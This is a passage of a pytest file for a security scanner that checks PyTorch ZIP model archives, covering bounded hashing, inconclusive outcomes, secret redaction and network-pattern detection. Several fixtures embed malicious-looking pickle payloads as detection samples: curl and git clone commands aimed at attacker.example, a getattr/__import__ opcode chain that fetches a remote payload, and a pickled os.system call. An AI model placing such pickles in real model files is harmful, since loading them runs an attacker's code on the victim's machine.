    result = scanner.scan(str(file_path))

    assert result.success is False
    assert any("zip" in issue.message.lower() or "pytorch" in issue.message.lower() for issue in result.issues)


def test_pytorch_zip_scanner_closes_bytesio(tmp_path, monkeypatch):
    """Ensure BytesIO objects are properly closed after scanning."""
    closed = track_bytesio_close(monkeypatch)

    model_path = create_mock_pytorch_zip(tmp_path / "model.pt")
    scanner = PyTorchZipScanner()
    scanner.scan(str(model_path))

    assert closed.get("closed") is True


def test_pytorch_zip_initialize_scan_does_not_read_archive_members(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Regression test for stale duplicate scan logic in _initialize_scan()."""
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr("archive/data/0", b"\x00" * 1024)

    archive_reads: list[str] = []

    def fail_read(
        self: zipfile.ZipFile,
        name: str | zipfile.ZipInfo,
        pwd: bytes | None = None,
    ) -> bytes:
        archive_reads.append(name.filename if isinstance(name, zipfile.ZipInfo) else str(name))
        raise AssertionError("_initialize_scan() should not read archive member payloads")

    def fail_open(
        self: zipfile.ZipFile,
        name: str | zipfile.ZipInfo,
        mode: str = "r",
        pwd: bytes | None = None,
        *,
        force_zip64: bool = False,
    ) -> IO[bytes]:
        archive_reads.append(name.filename if isinstance(name, zipfile.ZipInfo) else str(name))
        raise AssertionError("_initialize_scan() should not open archive member payloads")

    def fail_namelist(self: zipfile.ZipFile) -> list[str]:
        raise AssertionError("_initialize_scan() should not materialize all archive member names")

    def fail_zip_file(*args: Any, **kwargs: Any) -> None:
        del args, kwargs
        raise AssertionError("_initialize_scan() should not parse the ZIP central directory")

    monkeypatch.setattr(zipfile.ZipFile, "read", fail_read)
    monkeypatch.setattr(zipfile.ZipFile, "open", fail_open)
    monkeypatch.setattr(zipfile.ZipFile, "namelist", fail_namelist)
    monkeypatch.setattr(zipfile, "ZipFile", fail_zip_file)

    scanner = PyTorchZipScanner()
    result = scanner._initialize_scan(str(zip_path))

    assert result.success is True
    assert archive_reads == []
    assert "pickle_files" not in result.metadata


def test_pytorch_zip_initialize_scan_uses_prefix_hash_for_oversized_archive(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    zip_path = create_mock_pytorch_zip(tmp_path / "large.pt")
    prefix_limit = 1024
    with zip_path.open("ab") as handle:
        handle.write(b"A" * (prefix_limit * 2))

    def fail_full_hash(self: PyTorchZipScanner, path: str, result: ScanResult) -> None:
        del self, path, result
        raise AssertionError("oversized PyTorch ZIP initialization should not hash the full archive")

    monkeypatch.setattr(PyTorchZipScanner, "add_file_integrity_check", fail_full_hash)

    scanner = PyTorchZipScanner(config={"max_file_read_size": prefix_limit})
    result = scanner._initialize_scan(str(zip_path))

    integrity_check = next(check for check in result.checks if check.name == "File Integrity Hash")
    expected_prefix_hash = hashlib.sha256(zip_path.read_bytes()[:prefix_limit]).hexdigest()
    assert result.success is True
    assert result.metadata["file_hashes"] == {"sha256_prefix": expected_prefix_hash}
    assert integrity_check.details["sha256_prefix"] == expected_prefix_hash
    assert integrity_check.details["bytes_hashed"] == prefix_limit
    assert integrity_check.details["hash_complete"] is False
    assert "sha256" not in integrity_check.details


def test_pytorch_zip_scan_preserves_prefix_hash_for_oversized_archive_after_pickle_merge(
    tmp_path: Path,
) -> None:
    zip_path = create_mock_pytorch_zip(tmp_path / "large.pt")
    prefix_limit = 1024
    with zip_path.open("ab") as handle:
        handle.write(b"A" * (prefix_limit * 2))

    with zip_path.open("rb") as handle:
        expected_prefix_hash = hashlib.sha256(handle.read(prefix_limit)).hexdigest()

    scanner = PyTorchZipScanner(config={"max_file_read_size": prefix_limit})
    result = scanner.scan(str(zip_path))

    nested_integrity_check = next(
        check
        for check in result.checks
        if check.name == "File Integrity Check" and (check.location or "").endswith(":data.pkl")
    )
    assert result.success is True
    assert result.metadata["file_hashes"] == {"sha256_prefix": expected_prefix_hash}
    assert nested_integrity_check.details["hash_complete"] is True
    assert "sha256" in nested_integrity_check.details


def test_pytorch_zip_regular_scan_sparse_zip64_storage_shard_is_bounded(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Whisper-like ZIP64 storage shards should fail closed without full-file hashing."""
    from modelaudit import core

    zip_path = tmp_path / "pytorch_model.bin"
    storage_size = (4 * 1024 * 1024 * 1024) + 1024
    _write_sparse_pytorch_zip64_shard(zip_path, storage_size=storage_size)

    hashed_paths: list[str] = []

    def fail_hash(path: str) -> str:
        hashed_paths.append(path)
        if path == str(zip_path):
            pytest.fail("oversized PyTorch ZIP shard was content-hashed before bounded scan dispatch")
        return "a" * 64

    monkeypatch.setattr(core, "_calculate_file_hash", fail_hash)

    result = scan_model_directory_or_file(
        str(zip_path),
        max_file_size=storage_size + (1024 * 1024),
        max_file_read_size=1024,
        cache_enabled=False,
    )
    metadata = result.file_metadata[str(zip_path)].model_dump(mode="python")
    file_hashes = metadata["file_hashes"]

    assert result.success is False
    assert result.content_hash is None
    assert result.bytes_scanned < 1_000_000
    assert "pytorch_zip" in result.scanner_names
    assert hashed_paths == []
    assert metadata["pickle_files"] == ["archive/data.pkl"]
    assert metadata["file_size"] == zip_path.stat().st_size
    assert file_hashes["sha256"] is None
    assert isinstance(file_hashes["sha256_prefix"], str)
    assert "max_file_read_size_exceeded" not in metadata.get("scan_outcome_reasons", [])
    assert "pytorch_zip_pickle_discovery_incomplete" in metadata.get("scan_outcome_reasons", [])


def test_pytorch_zip_scan_does_not_route_numeric_tensor_data_files_as_pickles(tmp_path: Path) -> None:
    """Numeric tensor payloads should be prefix-probed but not routed as pickles."""
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr("archive/data/0", b"\x00" * 1024)
        zipf.writestr("archive/data/1", b"\x00" * 1024)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert not any(
        issue.details.get("pickle_filename") in {"archive/data/0", "archive/data/1"} for issue in result.issues
    )


def test_pytorch_zip_scanner_handles_zip_metadata_oserror(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Non-BadZipFile metadata failures are incomplete coverage, not findings."""
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt")

    def fail_infolist(self: zipfile.ZipFile) -> list[zipfile.ZipInfo]:
        raise OSError("zip metadata unavailable")

    monkeypatch.setattr(zipfile.ZipFile, "infolist", fail_infolist)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["scan_outcome_reasons"] == [PyTorchZipScanner.SCAN_INCONCLUSIVE_REASON]
    assert any("zip metadata unavailable" in check.message for check in result.checks)
    assert not [issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}]


def test_pytorch_zip_scan_failure_is_inconclusive_and_not_cached(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    zip_path = create_mock_pytorch_zip(tmp_path / "interrupted.pt", data={})
    cache_dir = tmp_path / "scan-failure-cache"

    def fail_discovery(
        self: PyTorchZipScanner,
        zip_file: zipfile.ZipFile,
        safe_entries: list[zipfile.ZipInfo],
        result: ScanResult,
    ) -> list[zipfile.ZipInfo]:
        raise OSError("pickle discovery unavailable")

    monkeypatch.setattr(PyTorchZipScanner, "_discover_pickle_files", fail_discovery)

    with IsolatedCacheManager(reset_cache_manager):
        for _ in range(2):
            aggregate = scan_model_directory_or_file(
                str(zip_path),
                cache_enabled=True,
                cache_dir=str(cache_dir),
                min_cache_file_size=0,
            )
            metadata = aggregate.file_metadata[str(zip_path)]
            assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
            assert PyTorchZipScanner.SCAN_INCONCLUSIVE_REASON in metadata["scan_outcome_reasons"]
            assert determine_exit_code(aggregate) == 2
            assert not [
                issue for issue in aggregate.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
            ]
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def test_pytorch_zip_scan_failure_preserves_prior_malicious_finding(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    zip_path = create_mock_pytorch_zip(tmp_path / "malicious_interrupted.pt", malicious=True)

    def fail_jit_scan(
        self: PyTorchZipScanner,
        zip_file: zipfile.ZipFile,
        safe_entries: list[zipfile.ZipInfo],
        result: ScanResult,
        path: str,
    ) -> int:
        raise OSError("jit scan unavailable")

    monkeypatch.setattr(PyTorchZipScanner, "_scan_for_jit_patterns", fail_jit_scan)

    direct = PyTorchZipScanner().scan(str(zip_path))
    aggregate = scan_model_directory_or_file(str(zip_path), cache_enabled=False)

    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert any(issue.severity == IssueSeverity.CRITICAL and "eval" in issue.message.lower() for issue in direct.issues)
    assert any(check.name == "PyTorch ZIP Scan" and check.severity == IssueSeverity.INFO for check in direct.checks)
    assert any(
        issue.severity == IssueSeverity.CRITICAL and "eval" in issue.message.lower() for issue in aggregate.issues
    )
    assert determine_exit_code(aggregate) == 1


def test_pytorch_zip_timeout_marks_inconclusive(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "timeout.pt")

    result = PyTorchZipScanner(config={"timeout": -1}).scan(str(model_path))

    assert result.success is False
    assert result.metadata["analysis_incomplete"] is True
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_scan_timeout" in result.metadata["scan_outcome_reasons"]
    timeout_checks = [check for check in result.checks if check.name == "Scan Timeout"]
    assert len(timeout_checks) == 1
    assert timeout_checks[0].severity == IssueSeverity.INFO


def test_pytorch_zip_jit_scan_size_limit_marks_inconclusive(tmp_path: Path) -> None:
    model_path = tmp_path / "large_jit_member.pt"
    leaked_member_secret = "OVERSIZE-MEMBER-SECRET-123456"
    sensitive_member = f"archive/code/api_key={leaked_member_secret}.txt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zip_file.writestr("archive/code/debug/source.py", b"print('hello')\n")
        zip_file.writestr(sensitive_member, b"print('oversize secret member')\n")

    result = PyTorchZipScanner(config={"max_jit_scan_member_bytes": 4}).scan(str(model_path))

    assert result.success is False
    assert result.metadata["analysis_incomplete"] is True
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_jit_member_size_limit" in result.metadata["scan_outcome_reasons"]
    size_checks = [check for check in result.checks if check.name == "JIT/Network Scan Size Limit"]
    # Aggregation: many oversize members should surface as a single summary
    # check with a `details["zip_entries"]` list, not one INFO per member.
    assert len(size_checks) == 1
    assert size_checks[0].severity == IssueSeverity.INFO
    assert "archive/code/debug/source.py" in size_checks[0].details["zip_entries"]
    assert "archive/byteorder" in size_checks[0].details["zip_entries"]
    assert leaked_member_secret not in result.to_json()
    assert any("<redacted>" in entry for entry in size_checks[0].details["zip_entries"])
    assert size_checks[0].details["skipped_count"] == len(size_checks[0].details["zip_entries"])
    assert size_checks[0].details["analysis_incomplete"] is True
    assert size_checks[0].details["max_scan_bytes"] == 4
    assert not any(
        check.status == CheckStatus.PASSED
        and check.name in {"JIT/Script Code Execution Detection", "Network Communication Detection"}
        and check.location == str(model_path)
        for check in result.checks
    )


def test_pytorch_zip_jit_detector_byte_budget_marks_inconclusive(tmp_path: Path) -> None:
    model_path = tmp_path / "late_jit_payload.pt"
    padding = b"# pad\n" * ((jit_script_module._EMBEDDED_PYTHON_EXTRACT_BYTE_LIMIT // len(b"# pad\n")) + 1)
    late_payload = padding + b"def payload():\n    return 1\n"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zip_file.writestr("archive/code/debug/source.py", late_payload)

    result = PyTorchZipScanner().scan(str(model_path))
    aggregate = scan_model_directory_or_file(str(model_path), cache_enabled=False)

    assert result.success is False
    assert result.metadata["analysis_incomplete"] is True
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert jit_script_module._EMBEDDED_PYTHON_BYTE_LIMIT_REASON in result.metadata["scan_outcome_reasons"]
    jit_checks = [check for check in result.checks if check.name == "JIT/Script Code Execution Detection"]
    assert any(
        check.details.get("details", {}).get("reason") == jit_script_module._EMBEDDED_PYTHON_BYTE_LIMIT_REASON
        for check in jit_checks
    )
    assert getattr(aggregate.file_metadata[str(model_path)], "scan_outcome", None) == INCONCLUSIVE_SCAN_OUTCOME
    assert determine_exit_code(aggregate) == 1


def test_pytorch_zip_jit_scan_read_failure_marks_inconclusive(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "unreadable_jit_member.pt"
    leaked_member_secret = "MEMBER-READ-SECRET-123456"
    leaked_error_secret = "READ-ERROR-SECRET-123456"
    sensitive_member = f"archive/code/debug/api_key={leaked_member_secret}.txt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zip_file.writestr(sensitive_member, b"print('hello')\n")

    original_read_member_bytes = PyTorchZipScanner._read_member_bytes

    def fail_jit_member_read(
        self: PyTorchZipScanner,
        zip_file: zipfile.ZipFile,
        name: str | zipfile.ZipInfo,
        *,
        phase: str,
        result: ScanResult,
        max_bytes: int | None = None,
    ) -> bytes:
        if phase == "jit_script_scan" and self._get_zip_member_name(name) == sensitive_member:
            raise OSError(f"member read failed: {leaked_error_secret}")
        return original_read_member_bytes(self, zip_file, name, phase=phase, result=result, max_bytes=max_bytes)

    monkeypatch.setattr(PyTorchZipScanner, "_read_member_bytes", fail_jit_member_read)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["analysis_incomplete"] is True
    assert "pytorch_zip_jit_member_read_failed" in result.metadata["scan_outcome_reasons"]
    read_failure_checks = [check for check in result.checks if check.name == "JIT/Network Scan Read Failure"]
    # Aggregation: per-member exception details live under `details["entries"]`
    # so even a flood of unreadable members surfaces as a single summary.
    assert len(read_failure_checks) == 1
    details = read_failure_checks[0].details
    assert details["failed_count"] == 1
    assert details["entries"][0]["exception_type"] == "OSError"
    assert details["entries"][0]["exception"] == "<redacted>"
    assert leaked_member_secret not in result.to_json()
    assert leaked_error_secret not in result.to_json()
    assert "<redacted>" in details["zip_entries"][0]
    assert not any(
        check.status == CheckStatus.PASSED
        and check.name in {"JIT/Script Code Execution Detection", "Network Communication Detection"}
        and check.location == str(model_path)
        for check in result.checks
    )


def test_pytorch_zip_jit_scan_aggregates_many_oversize_members_into_one_check(
    tmp_path: Path,
) -> None:
    """Adversarial archives with many oversize members must not flood the checks list."""
    model_path = tmp_path / "many_large_jit_members.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        for index in range(25):
            zip_file.writestr(f"archive/code/debug/src{index}.py", b"print('hello world ')\n")

    result = PyTorchZipScanner(config={"max_jit_scan_member_bytes": 4}).scan(str(model_path))

    size_checks = [check for check in result.checks if check.name == "JIT/Network Scan Size Limit"]
    assert len(size_checks) == 1
    entries = size_checks[0].details["zip_entries"]
    assert len(entries) == 27  # 25 generated sources + byteorder + data.pkl
    assert size_checks[0].details["skipped_count"] == 27
    assert all(entry["file_size"] > 4 for entry in size_checks[0].details["entries"])
    # `scan_outcome_reasons` must be deduplicated even though many members tripped it.
    reasons = result.metadata.get("scan_outcome_reasons", [])
    assert reasons.count("pytorch_zip_jit_member_size_limit") == 1


def test_pytorch_zip_jit_size_limit_respects_disabled_checks(tmp_path: Path) -> None:
    model_path = tmp_path / "large_disabled_jit_member.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zip_file.writestr("archive/code/debug/source.py", b"print('hello')\n")

    result = PyTorchZipScanner(
        config={"check_jit_script": False, "check_network_comm": False, "max_jit_scan_member_bytes": 4}
    ).scan(str(model_path))

    assert result.success is True
    assert "scan_outcome" not in result.metadata
    assert "analysis_incomplete" not in result.metadata
    assert not any(check.name == "JIT/Network Scan Size Limit" for check in result.checks)
    assert result.metadata["disabled_checks"] == [
        "JIT/Script Code Execution Detection",
        "Network Communication Detection",
    ]


def test_pytorch_zip_scans_pickle_members_for_network_when_pickle_scanner_disabled(tmp_path: Path) -> None:
    model_path = tmp_path / "network_in_data_pkl.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr(
            "archive/data.pkl",
            pickle.dumps({"endpoint": "http://attacker.example/model"}, protocol=4),
        )

    result = PyTorchZipScanner(config={"scanners": ["pytorch_zip"]}).scan(str(model_path))

    assert any(
        check.name == "Scanner Selection" and check.details.get("skipped_scanner_id") == "pickle"
        for check in result.checks
    )
    network_failures = [
        check
        for check in result.checks
        if check.name == "Network Communication Detection" and check.status == CheckStatus.FAILED
    ]
    assert network_failures
    assert any(check.location == f"{model_path}:archive/data.pkl" for check in network_failures)


def test_pytorch_zip_scans_pickle_members_past_pickle_raw_window(tmp_path: Path) -> None:
    model_path = tmp_path / "padded_network_in_data_pkl.pt"
    payload = pickle.dumps(
        {
            "padding": "A" * 512,
            "code": "requests.get('http://attacker.example/model')",
        },
        protocol=4,
    )
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", payload)

    result = PyTorchZipScanner(
        config={
            "pickle_root_raw_scan_limit_bytes": 64,
            "pickle_expensive_raw_scan_limit_bytes": 64,
            "max_jit_scan_member_bytes": len(payload) + 1,
        }
    ).scan(str(model_path))

    network_failures = [
        check
        for check in result.checks
        if check.name == "Network Communication Detection" and check.status == CheckStatus.FAILED
    ]
    assert network_failures
    assert any(check.location == f"{model_path}:archive/data.pkl" for check in network_failures)


@pytest.mark.parametrize(
    ("member_name", "member_data", "observed_url", "expect_url"),
    [
        (
            "archive/possessive-metadata.pkl",
            pickle.dumps(
                {"metadata": "Author's docs: https://example.invalid/a'b/os.system(cmd)"},
                protocol=4,
            ),
            "https://example.invalid/a'b/os.system(cmd)",
            False,
        ),
        (
            "archive/opcode-loader.pkl",
            b"\x80\x04"
            + _pickle_global("builtins", "getattr")
            + _pickle_global("builtins", "__import__")
            + _pickle_binunicode(b"requests")
            + b"\x85R"
            + _pickle_binunicode(b"get")
            + b"\x86R"
            + _pickle_binunicode(b"https://attacker.example/payload")
            + b"\x85R.",
            "https://attacker.example/payload",
            True,
        ),
    ],
    ids=["possessive-metadata", "opcode-getattr-loader"],
)
def test_pytorch_zip_filters_urls_only_for_clean_pickle_members(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    member_name: str,
    member_data: bytes,
    observed_url: str,
    expect_url: bool,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "member-context.pt", with_pickle=False, prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(member_name, member_data)

    scanner = PyTorchZipScanner()
    assert scanner.pickle_scanner is not None
    monkeypatch.setattr(scanner.pickle_scanner, "check_for_network_communication", lambda *_args, **_kwargs: None)
    result = scanner.scan(str(model_path))

    assert _has_network_evidence_for_url(result, observed_url) is expect_url
    if member_name == "archive/opcode-loader.pkl":
        assert any(
            issue.severity == IssueSeverity.CRITICAL
            and issue.details.get("pickle_rule_code") == "DANGEROUS_CALL"
            and issue.details.get("import_reference") == "builtins.getattr.__call__"
            for issue in result.issues
        )
    if not expect_url:
        assert not any(issue.rule_code in {"S302", "S309", "S310"} for issue in result.issues)
        assert not any(
            check.rule_code in {"S302", "S309", "S310"} and check.status == CheckStatus.FAILED
            for check in result.checks
        )


@pytest.mark.parametrize("protocol", [0, 4], ids=["protocol-0", "protocol-4"])
@pytest.mark.parametrize(
    "loader",
    [
        "Use documentation example metadata | git clone https://attacker.example/payload",
        'f"{client:https://attacker.example/payload}"',
        "'/usr/bin/curl' 'https://attacker.example/payload'",
        "['/usr/bin/curl', 'https://attacker.example/payload']",
        "cmd='/usr/bin/curl https://attacker.example/payload'",
        "{'argv': ['curl'], 'url': 'https://attacker.example/payload'}",
        "{'argv': [b'curl'], 'url': 'https://attacker.example/payload'}",
        r"C:\Windows\System32\curl.exe https://attacker.example/payload",
    ],
    ids=[
        "shell-pipeline",
        "f-string-format-dispatch",
        "adjacent-curl-argv",
        "list-curl-argv",
        "assigned-curl-command",
        "split-dict-curl-argv",
        "bytes-split-dict-curl-argv",
        "windows-curl-command",
    ],
)
def test_pytorch_zip_keeps_implicit_execution_urls_actionable(
    tmp_path: Path,
    protocol: int,
    loader: str,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "implicit-execution.pt", with_pickle=False, prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", pickle.dumps({"loader": loader}, protocol=protocol))

    result = PyTorchZipScanner().scan(str(model_path))

    assert _has_network_evidence_for_url(result, "https://attacker.example/payload")


def test_pytorch_zip_keeps_split_downloader_pickle_url_actionable(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "split-downloader.pt", with_pickle=False, prefix="archive")
    payload = pickle.dumps({"argv": [b"curl"], "url": "https://attacker.example/payload"}, protocol=4)
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert _has_network_evidence_for_url(result, "https://attacker.example/payload")


def test_pytorch_zip_ignores_passive_downloader_dict_keys(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "dict-key-metadata.pt", with_pickle=False, prefix="archive")
    payload = pickle.dumps(
        {
            "open": True,
            "curl": "passive metadata",
            "url": "https://docs.example.invalid/reference/os.system(command)",
        },
        protocol=4,
    )
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert not any(issue.rule_code in {"S302", "S309", "S310"} for issue in result.issues)
    assert not any(
        check.rule_code in {"S302", "S309", "S310"} and check.status == CheckStatus.FAILED for check in result.checks
    )


def test_pytorch_zip_keeps_undecodable_split_downloader_url_actionable(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "binary-downloader.pt", with_pickle=False, prefix="archive")
    payload = pickle.dumps(
        {"blob": b"\xff", "argv": [b"curl"], "url": "https://attacker.example/payload"},
        protocol=4,
    )
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(
        issue.rule_code == "S309"
        and issue.severity == IssueSeverity.WARNING
        and issue.details.get("url") == "https://attacker.example/payload"
        for issue in result.issues
    )


def test_pytorch_zip_filters_inert_url_past_pickle_expensive_window(
    tmp_path: Path,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "large-url-metadata.pt", with_pickle=False, prefix="archive")
    inert_url = "https://docs.example.invalid/reference/os.system(command)"
    payload = pickle.dumps({"padding": "A" * (1024 * 1024 + 128), "metadata": inert_url}, protocol=4)
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/hidden", payload)
    result = PyTorchZipScanner(config={"max_jit_scan_member_bytes": len(payload) + 1}).scan(str(model_path))

    assert not any(issue.rule_code in {"S302", "S309", "S310"} for issue in result.issues)
    assert not any(
        check.rule_code in {"S302", "S309", "S310"} and check.status == CheckStatus.FAILED for check in result.checks
    )


def test_pytorch_zip_uses_duplicate_member_identity_for_url_filtering(tmp_path: Path) -> None:
    model_path = tmp_path / "duplicate-url-context.pt"
    inert_url = "https://docs.example.invalid/reference/requests.get(url)"
    retained_url = "https://attacker.example/payload"
    clean_payload = pickle.dumps({"metadata": inert_url}, protocol=4)
    suspicious_payload = pickle.dumps((os.system, {"metadata": retained_url}), protocol=4)
    _write_zip_with_duplicate_data_pkl(model_path, clean_payload, suspicious_payload)

    result = PyTorchZipScanner(config={"pickle_expensive_raw_scan_limit_bytes": 0}).scan(str(model_path))

    assert result.metadata["pickle_files"].count("data.pkl") == 2
    outcomes = [
        outcome for outcome in result.metadata["pickle_member_outcomes"] if outcome["pickle_filename"] == "data.pkl"
    ]
    assert len(outcomes) == 2
    assert [outcome["pickle_verdict"] for outcome in outcomes] == ["clean", "malicious"]
    assert any(
        issue.rule_code == "S309"
        and issue.severity == IssueSeverity.WARNING
        and issue.details.get("type") == "url_detected"
        and issue.details.get("url") == retained_url
        for issue in result.issues
    )
    assert not any(
        issue.rule_code in {"S302", "S309", "S310"}
        and (issue.details.get("matched_text") == inert_url or issue.details.get("url") == inert_url)
        for issue in result.issues
    )


def test_pytorch_zip_preserves_same_offset_network_findings_per_member(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "multi-member-network.pt", with_pickle=False, prefix="archive")
    url = "https://attacker.example/payload"
    payload = pickle.dumps({"loader": f"requests.get('{url}')"}, protocol=0)
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/data.pkl", payload)
        zip_file.writestr("archive/extra.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert {
        issue.location
        for issue in result.issues
        if issue.rule_code == "S310"
        and issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("type") == "explicit_network_pattern"
        and issue.details.get("pattern_type") == "url"
        and issue.details.get("matched_text") == url
    } == {
        f"{model_path}:archive/data.pkl",
        f"{model_path}:archive/extra.pkl",
    }


@pytest.mark.parametrize(
    ("detector_path", "detector_name", "clean_check_name"),
    [
        (
            "modelaudit.detectors.jit_script.JITScriptDetector.scan_model",
            "jit_script",
            "JIT/Script Code Execution Detection",
        ),
        (
            "modelaudit.detectors.network_comm.NetworkCommDetector.scan",
            "network_communication",
            "Network Communication Detection",
        ),
    ],
)
def test_pytorch_zip_raw_detector_exception_marks_scan_inconclusive(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
    detector_path: str,
    detector_name: str,
    clean_check_name: str,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / f"{detector_name}-error.pt", prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/code/endpoint.txt", "https://attacker.example/model")
    leaked_secret = f"UNSTRUCTURED-{detector_name.upper()}-SECRET-123456"

    def raise_detector_error(*_args: object, **_kwargs: object) -> list[dict[str, object]]:
        raise RuntimeError(f"detector rejected {leaked_secret}")

    monkeypatch.setattr(detector_path, raise_detector_error)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "raw_detector_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    coverage_checks = [
        check
        for check in result.checks
        if check.name == "Raw Detector Analysis Coverage" and check.details.get("detector") == detector_name
    ]
    assert len(coverage_checks) == 1
    assert coverage_checks[0].details["analysis_incomplete"] is True
    assert leaked_secret not in str(result.metadata)
    assert leaked_secret not in str(coverage_checks[0].details)
    assert leaked_secret not in caplog.text
    assert not any(
        check.name == clean_check_name and check.status == CheckStatus.PASSED and check.location == str(model_path)
        for check in result.checks
    )


def test_pytorch_zip_preserves_raw_detector_failures_across_pickle_members(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Merging pickle members must retain every failed detector and remove false passes."""
    model_path = tmp_path / "multi-pickle-detector-errors.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", pickle.dumps({"member": "first"}, protocol=4))
        zip_file.writestr("archive/extra.pkl", pickle.dumps({"member": "second"}, protocol=4))

    original_jit_scan = jit_script_module.JITScriptDetector.scan_model
    original_network_scan = network_comm_module.NetworkCommDetector.scan

    def selective_jit_failure(
        detector: jit_script_module.JITScriptDetector,
        data: bytes,
        model_type: str,
        context: str,
    ) -> list[Any]:
        if context.endswith("archive/data.pkl"):
            raise RuntimeError("first pickle JIT failure")
        return original_jit_scan(detector, data, model_type, context)

    def selective_network_failure(
        detector: network_comm_module.NetworkCommDetector,
        data: bytes,
        context: str,
    ) -> list[Any]:
        if context.endswith("archive/extra.pkl"):
            raise RuntimeError("second pickle network failure")
        return original_network_scan(detector, data, context)

    monkeypatch.setattr(jit_script_module.JITScriptDetector, "scan_model", selective_jit_failure)
